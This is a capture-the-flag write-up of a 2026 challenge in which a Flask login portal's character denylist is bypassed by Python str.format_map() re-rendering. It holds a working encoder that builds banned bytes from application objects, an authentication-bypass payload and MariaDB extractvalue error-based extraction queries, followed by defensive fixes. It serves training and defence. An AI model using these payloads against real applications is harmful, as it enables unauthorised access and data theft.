# BurntheWAF — a denylist undone by Python format-string re-rendering

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | The Grid Under Siege |
| **Category** | Database Exploitation (DX) |
| **Difficulty** | Proficient · 210 pts |
| **Target** | `10.6.65.174:5000` — Werkzeug/3.1.3 (Python 3.9.25), MariaDB backend |
| **Flag** | `FLAG{S4n1t1z3_4ll_But_50uRc3_H45_W4y_In}` |

**Print edition:** [`pdf/burn-the-waf.pdf`](../pdf/burn-the-waf.pdf)


## TL;DR

A Relay-facing login portal hides behind a home-rolled "WAF" that rejects a long denylist of
characters in the login fields. The filter is real and is enforced exactly — but it protects the
wrong string. The `QueryBuilder` does not parameterise its SQL; it assembles the query with Python's
`str.format_map()` over a template, and that substitution loop re-parses our *already validated*
input as a Python format string. Anything shaped like `{name}` in our value is evaluated by the
server after the WAF check, and the evaluated result is spliced into the SQL. Every byte the WAF
forbids — a lone quote, a space, parentheses, a comma — can be manufactured at render time from the
application's own objects. That gives full SQL injection, and the flag comes out of the `flags`
table via error-based extraction.

## The brief

> One of the Relay's public-facing portals hides behind a web application firewall (WAF) its
> operators are sure makes them untouchable — the Relay being the web of front companies that serves
> The Broadcaster, the voice that hijacks the 6pm news. The firewall thinks it is in control: it
> blocks, filters and sanitises every request, and behind that confidence sits exactly what the
> taskforce has come for. The warrant covers anything The Broadcaster controls, so go through the
> door it believes is sealed. Think you're safe behind a WAF? Think again — your payloads have other
> plans. Get past it, burn the WAF, and watch it crumble.

**Flag format:** `FLAG{BUrNth3W4f}` · **Skills:** Database Exploitation (DX)

## What we were looking at

| Item | Detail |
|---|---|
| Target | `10.6.65.174:5000` |
| Service | Flask/Werkzeug login portal (Werkzeug 3.1.3, Python 3.9.25) backed by MariaDB |
| Supplied artefacts | Full source handout in `file_for_participants/`: `app.py`, `init.sql`, `Dockerfile`, `start.sh`, two templates |
| Credentials | `admin:password123` seeded in `init.sql` — but it does not authenticate against the live instance |

In the campaign story this is one of the Relay's front-company portals, and the whole point is that
its operators trust the firewall implicitly. We were given the source, which is the unusual part of
this challenge: the "WAF" was never a mystery to reverse, so the real task was to find the logical
gap between *what is checked* and *what is executed*.

## Attack chain at a glance

```text
 [1] WAF check_malicious()          rejects ' " \ / * - ; # ( ) , and space — on the RAW field
      │  confirmed byte by byte from the flash message
      ▼
 [2] QueryBuilder re-renders SQL    with str.format_map()  ← runs AFTER the check
      │  a "{name}" left in the username is evaluated at render time, unchecked
      ▼
 [3] Bytes synthesised from objects {zzz.get_value.__name__!r:.1} → "'"
      │  {zzz!s:>1} → " "   ·   {zzz.get_value.__globals__[DirtyString].WAF[9..12]} → ( ) ,
      ▼
 [4] Auth bypass                    admin'or'a  →  WHERE username='admin'or'a' AND password='…'
      ▼
 [5] Error-based extraction         extractvalue(1,concat(0x7e,SUBSTR((SELECT flag…),N)))
      └─▶ FLAG{S4n1t1z3_4ll_But_50uRc3_H45_W4y_In}
          (verify with a 0x… literal — the flag's own { } are eaten by format_map)
```

## Reconnaissance

1. Fingerprint the stack.

```bash
$ nmap -sV -sC -p- --min-rate 2000 10.6.65.174
5000/tcp open  http  Werkzeug httpd 3.1.3 (Python 3.9.25)

$ curl -si http://10.6.65.174:5000/
# 200 OK, plain login form (templates/login.html)
```

**Read:** a single Flask service, no database port exposed — the DB is reached only through the app.

2. Read the shipped `init.sql`, which is decisive because it names a second table.

```sql
CREATE TABLE users (id, username, password);
CREATE TABLE flags (id, flag);
INSERT INTO users VALUES ('admin', 'password123');
INSERT INTO flags VALUES ("FLAG{dummy_flag}");   -- replaced in the deployed build
```

**Read:** the flag lives in `flags`, not in the user table, and `admin:password123` is a decoy the
deployed build has replaced — so the flag has to be exfiltrated from the database.

3. Character-map the filter against the live instance, one byte at a time (`a<CHAR>b` as username).

| Byte | Result | Byte | Result |
|---|---|---|---|
| `'` `"` `\` `/` `*` `-` `;` `#` `(` `)` `,` SPACE | **BLOCK** (`Malicious character found in 'username'`) | `= ! < > @ : { } [ ] _ $ ^ ~ \` ? . + %` | accepted |
| `\t` `\n` `\r` `\x00` | **BLOCK** (`Non-printable charcter`) | letters / digits | accepted |

**Read:** the filter is enforced exactly as written — and every blocked request flashes its reason
on the login page, which makes the app its own error oracle.

## The investigation

### Hypothesis 1 — the denylist is the whole defence, so a non-blocked byte gets us in

Our first assumption was that SQL injection just needed a quote and a space, and that some
character the list forgot would serve. The live sweep killed that idea: every byte in the source's
denylist really is blocked, and blocked output is a flash message, so we could watch each byte get
refused in turn. The list also has a hidden bug we found while reading `app.py`: it is written
`["+", "%"]` with no comma, so Python concatenates the two elements into the single string `"+%"`.
The check is `for char in value: if char in WAF`, and a two-character element can never equal a
single character — so both `+` and `%` pass. That told us the author *believed* URL-encoding was the
only way in (`%27` for a quote, `+` for a space).

### Hypothesis 2 — URL-encode the payload

The natural follow-up was to send `%27` and `+`. It fails for a boring reason: the form values are
read raw, not URL-decoded, so `%27` reaches the SQL as the literal four characters `%27`, not as a
quote. The intended block was a defence against an attack vector that does not exist here. We
recorded this and moved on.

### Hypothesis 3 — the query builder re-renders our input as a format string

Reading `app.py` carefully showed the sink:

```python
qb = QueryBuilder(
    "SELECT * FROM users WHERE username = '{username}' AND password = '{password}'",
    [dirtyUsername, dirtyPassword])
sanitized_query = qb.build_query()
```

`build_query()` loops while `re.findall(r"\{(\w+)\}", query)` still matches, calling
`query.format_map(...)` on each pass. Pass 1 substitutes `{username}` and `{password}` — *after* the
WAF check. Pass 2 sees **our text** now embedded in the query string, and `format_map` parses it:
attribute access, indexing, conversions and format specs all work. There is no parameter binding
anywhere — the result goes to `cursor.execute(sanitized_query)` verbatim. The filter and the sink
are looking at different strings. This was the model that survived contact.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| Direct `admin' --` style payloads | blocked on `'` and `-` | the denylist is enforced on raw input, no bypass there |
| URL-encoding (`%27`, `+`, `%20`) | `%27` reaches SQL literally, `+` and `%` pass but do nothing | form values are not URL-decoded; the intended block guards a dead vector |
| Sending the flag text literally in a `WHERE flag='...'` comparison | "Invalid credentials" for both the right *and* wrong flag | the `{...}` in the flag is eaten by the placeholder regex, mangles the SQL |
| `{zzz.__class__}` as a probe | renders `<class '__main__.DirtyString'>` | confirms the re-render, but the output is useless as SQL |
| A literal `{` without a closing `\w+}` | `ValueError: Single '{' encountered`, hidden as "Invalid credentials" | unpaired braces crash `format_map` silently |

The pattern behind the failures: everything that assumed the WAF and the SQL sink consumed the same
string was wrong. The breakthrough was abandoning "find a character the list missed" in favour of
"make the server *produce* the forbidden characters itself".

## The breakthrough

The insight that unlocked everything was that a format field's **output**, not its input, is what
reaches the SQL — and the input only has to survive the denylist. `repr()` of a method name is a
quoted string; the precision spec `.1` truncates it to a single `'`. The same idea generalises:
`!s` of a throwaway object that renders empty, right-aligned to width 1, emits one space; and the
application's *own* WAF list literally contains `(`, `)` and `,`, so indexing
`DirtyString.WAF` hands those back. The firewall's denylist became the dictionary we built the
exploit from. In effect, we turned the application into its own compiler: we never sent a forbidden
byte, we sent a *program* that emitted one.

## Exploitation

### Step 1 — a synthesiser that builds banned bytes out of Python objects

A dummy `{zzz}` must be present so `zzz` is a registered mapping key — otherwise `__getitem__`
raises `KeyError` and the route swallows it as "Invalid credentials".

| Wanted | Payload fragment | Why |
|---|---|---|
| `'` | `{zzz.get_value.__name__!r:.1}` | `repr('get_value')` = `'get_value'`, precision `.1` keeps only `'` |
| ` ` | `{zzz!s:>1}` | `str()` of the throwaway object is empty, right-aligned to width 1 = one space |
| `(` | `{zzz.get_value.__globals__[DirtyString].WAF[9]}` | index the app's own WAF list |
| `)` | `…WAF[10]}` | ditto |
| `,` | `…WAF[12]}` | ditto |

The full encoder:

```python
Q   = "{zzz.get_value.__name__!r:.1}"                    # '
LP  = "{zzz.get_value.__globals__[DirtyString].WAF[9]}"  # (
RP  = "{zzz.get_value.__globals__[DirtyString].WAF[10]}" # )
COM = "{zzz.get_value.__globals__[DirtyString].WAF[12]}" # ,
SP  = "{zzz!s:>1}"                                       # one space
MAP = {"'": Q, "(": LP, ")": RP, ",": COM, " ": SP}
def encode(sql):
    return "{zzz}" + "".join(MAP.get(c, c) for c in sql)
```

### Step 2 — authentication bypass with the weakest possible payload

`admin` always exists (`users` seeds it). Two lone quotes suffice, no space needed: sending
`admin'or'a` (encoded) renders

```sql
SELECT * FROM users WHERE username = 'admin'or'a' AND password = '***'
```

`AND` binds tighter than `OR`, so this is `username='admin' OR ('a' AND password='zzz')`; the admin
row matches and the app answers `Login successful!`. The admin panel itself is empty, confirming the
flag must be read from the DB.

### Step 3 — error-based extraction of the flag

MariaDB's `extractvalue` throws the evaluated XPath back at us, and the app flashes every MySQL
error, so each request is an oracle with no blind guessing:

```sql
nope'OR extractvalue(1,concat(0x7e,SUBSTR((SELECT flag FROM flags LIMIT 1),N)))OR'1'='1
```

MariaDB echoes at most 32 characters and appends `...` when it clips, so we extract in overlapping
windows:

| offset | leaked |
|---|---|
| 1 | `~FLAG{S4n1t1z3_4ll_But_50uRc3...` |
| 12 | `~z3_4ll_But_50uRc3_H45_W4y_In}` |
| 24 | `~0uRc3_H45_W4y_In}` |
| 29 | `~_H45_W4y_In}` |
| 33 | `~_W4y_In}` |
| 65 | `~` (end of string) |

Assembly: `FLAG{` + `S4n1t1z3_4ll_But_5` (offsets 1/12) + `0uRc3_H45_W4y_In}` (offset 24) =
`FLAG{S4n1t1z3_4ll_But_50uRc3_H45_W4y_In}` — 40 characters, consistent across every window.

### Step 4 — independent verification with a value oracle

The flag contains `{` `}`, which the placeholder regex eats, so a literal comparison silently
compares garbage. A hex-literal comparison avoids both quoting and the brace trap:

```sql
nope'OR (SELECT flag FROM flags LIMIT 1)=0x464c41477b53346e…496e7d OR '1'='0'
```

The exact flag returns `Login successful!`; the same hex with one extra byte appended, and the
literal `'a'` comparison, both return `Invalid credentials.` — a positive and a negative control.

## Capturing the flag

```text
FLAG{S4n1t1z3_4ll_But_50uRc3_H45_W4y_In}
```

We validated it three ways: the overlapping error-based windows all agreed on every character, the
hex-equality oracle returned a success only for the exact string (and failed for one byte more), and
the length is a consistent 40 characters matching the brief's format.

## How we solved it — reasoning

1. **Read the source before touching the box.** Two code smells stood out immediately: a hand-rolled
   character denylist, and a `QueryBuilder` assembling SQL with `str.format_map()` instead of
   parameters.
2. **Character-mapped the filter live.** The `["+", "%"]` no-comma bug proved the author expected
   URL-encoding to be the attack, and that the actual hole was elsewhere.
3. **Replicated `build_query()` offline** and watched it re-scan the query for `\{\w+\}` after every
   substitution — text we inject on pass 1 is parsed as a format string on pass 2.
4. **Turned Python evaluation into a character factory.** `repr()` + precision for `'`, alignment
   padding for a space, and indexing the app's own `DirtyString.WAF` list for `(` `)` `,`.
5. **Chose the loudest exfiltration channel.** `extractvalue()` error-based extraction is one request
   per window with no blind guessing, and the overlapping windows agreeing is what made the assembly
   trustworthy rather than a transcription.
6. **Re-verified with a value oracle.** Literal comparison fails because the flag's braces are eaten,
   so we switched to a hex literal and required a positive and a negative control.

## Traps and gotchas

- **Flag text with `{` `}` cannot be sent literally** — the placeholder regex replaces it with an
  empty string and mangles the SQL; verify with `0x…` hex instead.
- **The `{zzz}` key must be present** or every injected field raises `KeyError` (hidden as "Invalid
  credentials").
- **An unpaired `{`** makes `format_map` raise `ValueError: Single '{' encountered`, also hidden.
- **`subq_hex_nospace` is a syntax error** — the trailing hex digit must be separated from `OR` by a
  space primitive or a wrapping pair of parentheses.

## Defending against this

- Parameterise the query (`cursor.execute(sql, params)`), which removes the sink entirely; the format
  layer should only ever touch a placeholder, never attacker text.
- Validate the *final rendered* string, not the intermediate one — or escape after the last
  substitution, not before the first.
- Remove the re-scan loop from `build_query()`: a single-pass substitution cannot re-interpret
  attacker input as a format string.
- Fix the `["+", "%"]` list bug and reject non-printable bytes by codepoint, not by membership test
  against a string.

## Appendix — encoder and oracle

```python
# encode(sql) -> a format-string fragment that survives the WAF and renders to sql
Q   = "{zzz.get_value.__name__!r:.1}"
LP  = "{zzz.get_value.__globals__[DirtyString].WAF[9]}"
RP  = "{zzz.get_value.__globals__[DirtyString].WAF[10]}"
COM = "{zzz.get_value.__globals__[DirtyString].WAF[12]}"
SP  = "{zzz!s:>1}"
MAP = {"'": Q, "(": LP, ")": RP, ",": COM, " ": SP}
def encode(sql):
    return "{zzz}" + "".join(MAP.get(c, c) for c in sql)

# error-based window: SUBSTR((SELECT flag FROM flags LIMIT 1), N)
payload = "nope'OR extractvalue(1,concat(0x7e,SUBSTR((SELECT flag FROM flags LIMIT 1),N)))OR'1'='1"
```

## Tags

`waf-bypass`, `sqli`, `python-format-string-injection`, `flask`, `mariadb`, `error-based-extraction`, `adfcsa-csc`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(10.6.65.174), which expired at the end of the event; transcripts are the ones captured during the
solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
